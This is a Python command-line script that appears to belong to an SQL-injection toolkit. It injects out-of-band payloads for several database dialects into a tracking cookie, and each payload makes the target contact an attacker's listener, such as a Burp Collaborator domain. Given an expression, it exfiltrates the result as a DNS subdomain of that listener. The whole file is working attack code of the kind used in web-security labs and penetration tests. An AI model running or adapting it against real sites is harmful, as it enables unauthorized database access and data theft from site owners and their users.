#!/usr/bin/env python3
from __future__ import annotations

import argparse
from urllib.parse import quote

from ..client import Target, base_parser
from . import vectors
from .dialects import CANDIDATES


def main() -> None:
    ap = argparse.ArgumentParser(parents=[base_parser()])
    ap.add_argument("listener", help="OOB listener hostname (e.g. Burp Collaborator domain)")
    ap.add_argument("--path", default="/")
    ap.add_argument("--cookie", default="TrackingId")
    ap.add_argument("--expr", help="exfiltrate this expression (omit for interaction only)")
    args = ap.parse_args()
    fired: list[str] = []
    with Target.from_url(args.url, session=args.session, http2=False) as target:
        inj = target.grab_cookie(args.cookie) or "x"
        for dialect in CANDIDATES:
            if args.expr:
                suffix = dialect.oob_exfil(args.listener, args.expr)
            else:
                suffix = dialect.oob(args.listener)
            if suffix is None:
                continue
            payload = quote(vectors.OOB.format(inj=inj, suffix=suffix), safe="")
            target.get(args.path, inject={args.cookie: payload})
            fired.append(dialect.name)
    print("fired OOB payload for:", ", ".join(fired) or "(none)")
    if args.expr:
        print(f"the value is the subdomain prefixed to {args.listener} in the DNS interaction")
        print(f"(e.g. <VALUE>.{args.listener})")
    else:
        print(f"check {args.listener} for a DNS/HTTP interaction")


if __name__ == "__main__":
    main()
